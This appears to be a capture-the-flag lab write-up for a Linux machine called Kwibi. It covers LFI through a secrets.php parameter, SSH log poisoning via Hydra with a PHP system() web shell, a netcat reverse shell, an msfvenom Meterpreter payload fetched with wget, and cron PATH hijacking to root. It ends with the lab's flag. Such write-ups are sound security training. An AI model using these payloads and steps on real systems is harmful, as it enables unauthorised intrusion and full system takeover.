# Kwibi – Cybersecurity Lab

##  Overview

Kwibi is a Linux penetration testing lab focused on network enumeration, Local File Inclusion (LFI), log poisoning, PHP command execution, reverse shell access, Linux privilege escalation, and cron job misconfiguration.

The assessment begins with identifying exposed FTP, HTTP, and SSH services. Web enumeration reveals a vulnerable `secrets.php` page that accepts a filename through a URL parameter. This leads to an LFI vulnerability, which is further exploited through SSH authentication log poisoning to execute PHP commands and obtain a reverse shell as `www-data`.

During privilege escalation, a root cron job is found executing a command named `evolve` without an absolute path. Since the cron environment searches `/opt` before standard system directories, placing a malicious executable in `/opt` allows code execution as root.

##  Objectives

- Perform network and service enumeration.
- Identify hidden web application paths.
- Discover and exploit an LFI vulnerability.
- Understand SSH authentication log poisoning.
- Obtain a reverse shell using PHP command execution.
- Enumerate Linux permissions and SUID binaries.
- Identify insecure root cron job configurations.
- Exploit PATH hijacking for privilege escalation.
- Retrieve the final flag.

##  Lab Information

| Category | Details |
|---|---|
| Machine Name | Kwibi |
| Target IP | `10.0.0.240` |
| Hostname | Kwibi |
| Operating System | Linux – Ubuntu |
| Domain | N/A |
| FTP | vsftpd 3.0.2 |
| Web Server | Apache 2.4.7 (Ubuntu) |
| SSH | OpenSSH 6.6.1p1 |
| SSH Port | 2022 |
| Initial Access | `www-data` |
| Final Access | `root` |

##  Tools Used

- Kali Linux
- Nmap
- DIRB
- Hydra
- Netcat
- SSH
- msfvenom
- Metasploit Framework
- Python HTTP Server
- Linux command-line utilities

##  Methodology

### 1. Port Scanning and Service Enumeration

An initial Nmap scan is performed against the target:

nmap 10.0.0.240

<img width="898" height="550" alt="Screenshot 2026-11-30 173819" src="https://github.com/user-attachments/assets/2e35588b-7275-46f7-84c6-2bc927da8e84" />

A version detection scan is then performed:

nmap -sV -p 21,80,2022 10.0.0.240

**Discovered services:**

| Port | Service | Version |
|---|---|---|
| 21 | FTP | vsftpd 3.0.2 |
| 80 | HTTP | Apache 2.4.7 (Ubuntu) |
| 2022 | SSH | OpenSSH 6.6.1p1 |

The scan also identifies a `robots.txt` file containing several restricted paths.

### 2. Web Enumeration

The web server is accessed through a browser:

http://10.0.0.240/

<img width="1280" height="601" alt="Screenshot 2026-11-30 204830" src="https://github.com/user-attachments/assets/786922ec-afd2-462c-a80f-dcce21124b8d" />

The website displays the Apache2 Debian default page.

The `robots.txt` file is examined to identify interesting paths. It contains entries such as:
<img width="1066" height="613" alt="Screenshot 2026-11-30 204854" src="https://github.com/user-attachments/assets/0345e6ea-7a13-4c88-9cec-c8afe8696626" />

- `/secrets/`
- `/includes/`
- `/scripts/`
- `/adminlogin.html`
- `/info.php`
- `/users/passwords.txt`

DIRB is used to discover additional web directories and files:

dirb http://10.0.0.240/ /usr/share/dirb/wordlists/big.txt -X .php,.txt,.html,.bak,.zip,.conf

<img width="1079" height="545" alt="Screenshot 2026-11-30 204757" src="https://github.com/user-attachments/assets/ca5ea141-8f65-4b39-974f-8b85753e01da" />

**Important discoveries:**

- `adminlogin.html`
- `index.html`
- `info.php`
- `index.php`
- `robots.txt`
- `secrets.php`

### 3. Identifying the LFI Vulnerability

The discovered `secrets.php` page displays a message:

<img width="988" height="612" alt="Screenshot 2026-11-30 204919" src="https://github.com/user-attachments/assets/47e19e79-c496-4ef6-8297-027ba94f1f96" />

**"Want to gain access?"**

Clicking the link reveals that the page accepts a filename through a URL parameter:

http://10.0.0.240/secrets.php?file=readme.txt

<img width="942" height="607" alt="Screenshot 2026-11-30 204939" src="https://github.com/user-attachments/assets/0b708dff-bee6-412e-9d54-1ff982654b4a" />

This behavior suggests that the application reads files based on user-controlled input.

The `/etc/passwd` file is requested through the parameter:

http://10.0.0.240/secrets.php?file=/etc/passwd

<img width="797" height="612" alt="Screenshot 2026-11-30 205021" src="https://github.com/user-attachments/assets/7a0792bb-866a-4187-941e-e0231d9f0259" />

The server returns the contents of the file, confirming a Local File Inclusion (LFI) vulnerability.

The output also reveals a non-default user account named `ellen`.

### 4. SSH Authentication Log Enumeration

The same LFI vulnerability is used to access the SSH authentication log:

http://10.0.0.240/secrets.php?file=/var/log/auth.log

<img width="999" height="604" alt="Screenshot 2026-11-30 205413" src="https://github.com/user-attachments/assets/f969c07d-4f0b-41f5-a24f-50b839de6b70" />

The authentication log contains usernames submitted during SSH login attempts.

This creates an opportunity for log poisoning: if attacker-controlled PHP code is written into the log and subsequently included by the vulnerable PHP page, the server may execute that code.

### 5. Preparing the PHP Payload

A PHP payload is prepared to execute commands passed through a URL parameter.

The report uses:

<?php system($_GET[c]); ?>

<img width="861" height="610" alt="Screenshot 2026-11-30 205132" src="https://github.com/user-attachments/assets/69db793d-4cdd-4958-83dc-9402df843cb8" />

The objective is to place this PHP code inside the SSH authentication log through an SSH login attempt.

### 6. Log Poisoning Using Hydra

Hydra is used to send the PHP payload as the SSH login name to the target's SSH service on port 2022.

<img width="1275" height="437" alt="Screenshot 2026-11-30 205239" src="https://github.com/user-attachments/assets/1932ad56-08be-4146-b685-ccf67cc58950" />

The payload is submitted through authentication attempts, causing it to be recorded in the SSH authentication log.

The vulnerable `secrets.php` page is then used to include the log file.

When the PHP code inside the log is interpreted, commands supplied through the `c` parameter can execute on the target.

<img width="1260" height="707" alt="Screenshot 2026-11-30 205150" src="https://github.com/user-attachments/assets/53ec3531-3025-45b0-98f0-66abe6b357bb" />

### 7. Obtaining the Reverse Shell

A Netcat listener is started on the attacking machine:

nc -lvnp 1234

<img width="1216" height="820" alt="Screenshot 2026-12-14 171418" src="https://github.com/user-attachments/assets/6dac0dce-12f7-43a6-ab7e-0232381a643c" />

The PHP command execution vulnerability is used to execute a reverse shell command that connects back to the attacking machine.

A connection is received from Kwibi, providing a shell as:

www-data


The shell is upgraded to an interactive terminal using Python:

python -c 'import pty; pty.spawn("/bin/bash")'

### 8. Linux Enumeration

After obtaining access as `www-data`, the system is enumerated.

The current user is checked:

whoami

SUID binaries are enumerated:

find / -perm -u=s 2>/dev/null

The captured enumeration does not identify a directly useful SUID binary for privilege escalation.

### 9. Cron Job Enumeration

The system-wide cron configuration is examined:

cat /etc/crontab

<img width="1558" height="589" alt="Screenshot 2026-12-14 171147" src="https://github.com/user-attachments/assets/0164b33b-c263-4adc-b81e-54e73375327d" />

A suspicious entry is identified:

* * * * * root evolve

The cron job runs the command `evolve` as root every minute.

The PATH configuration is also important:

PATH=/opt:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin


Because `/opt` appears before the standard system directories, a file named `evolve` placed in `/opt` can be executed by the root cron job.

This is a PATH hijacking vulnerability.

### 10. Creating the Malicious Executable

A Linux Meterpreter reverse TCP payload is generated using msfvenom:

msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.0.0.71 LPORT=4444 -f elf -o evolve

<img width="825" height="287" alt="Screenshot 2026-11-30 210332" src="https://github.com/user-attachments/assets/ace57d70-5dd6-494d-a92b-f0c68c407cc1" />

A simple Python HTTP server is started to transfer the payload:

python3 -m http.server 80


From the `www-data` shell, the payload is downloaded:

cd /opt
wget http://10.0.0.71/evolve

<img width="701" height="439" alt="Screenshot 2026-11-30 210055" src="https://github.com/user-attachments/assets/0a266348-94cd-497c-b597-90d502a068b3" />

The PATH is updated so that `/opt` is searched first:


export PATH=/opt:$PATH

The executable permission is granted:

chmod 777 evolve

The malicious executable is now positioned where the root cron job will find it.

### 11. Root Access Through Cron PATH Hijacking

A Metasploit multi/handler is configured to receive the reverse connection.

The handler uses the corresponding payload and callback settings:

Payload: linux/x64/meterpreter/reverse_tcp
LHOST: 10.0.0.71
LPORT: 4444

<img width="658" height="530" alt="Screenshot 2026-11-30 210226" src="https://github.com/user-attachments/assets/a3fe7ed8-c4d3-4e33-bc5e-d14563195587" />

When the root cron job executes `evolve`, it finds and runs the malicious executable in `/opt`.

The reverse connection is received by Metasploit.

The following command is used to verify the session identity:

getuid

<img width="697" height="563" alt="Screenshot 2026-11-30 210248" src="https://github.com/user-attachments/assets/ec1bb4f2-018e-453f-8b1a-568f1e1f7f3a" />

The session reports:

Server username: root

This confirms successful privilege escalation.

### 12. Post-Exploitation and Flag Retrieval

After obtaining the root session, the root directory is accessed:

pwd

The directory contents are listed:

ls

The final flag is read:

cat flag.txt

<img width="608" height="321" alt="Screenshot 2026-11-30 210203" src="https://github.com/user-attachments/assets/743e972e-5e22-494f-b07c-5f80d1e2c89c" />

**Final Flag:**

```text
d7fccba57f4456a4724fb1dd7f17342a
```

##  Key Findings

| Finding | Description |
|---|---|
| Information Disclosure | `robots.txt` revealed potentially sensitive web paths. |
| Local File Inclusion | The `secrets.php` page accepted a user-controlled filename and exposed local files. |
| SSH Log Poisoning | Authentication log entries were used to introduce PHP code into an included log file. |
| Remote Command Execution | The LFI and log poisoning combination allowed PHP command execution. |
| Weak SSH Authentication | Hydra was used to submit repeated authentication attempts and poison the log. |
| Insecure Cron Configuration | A root cron job executed `evolve` without an absolute path. |
| PATH Hijacking | A malicious executable in `/opt` was executed by the root cron job. |
| Root Access | A reverse Meterpreter session was obtained with root privileges. |

##  Skills Learned

- Nmap network scanning.
- Service and version enumeration.
- Web directory discovery using DIRB.
- Understanding robots.txt.
- Local File Inclusion (LFI).
- SSH authentication log analysis.
- Log poisoning.
- PHP command execution.
- Reverse shell handling.
- Netcat listener configuration.
- Hydra usage.
- Linux SUID enumeration.
- Cron job enumeration.
- PATH hijacking.
- msfvenom payload generation.
- Metasploit reverse handler configuration.
- Linux privilege escalation.
This documentation is prepared for educational purposes and authorized cybersecurity lab practice only. The techniques demonstrated should only be used in systems and environments where explicit permission has been granted.
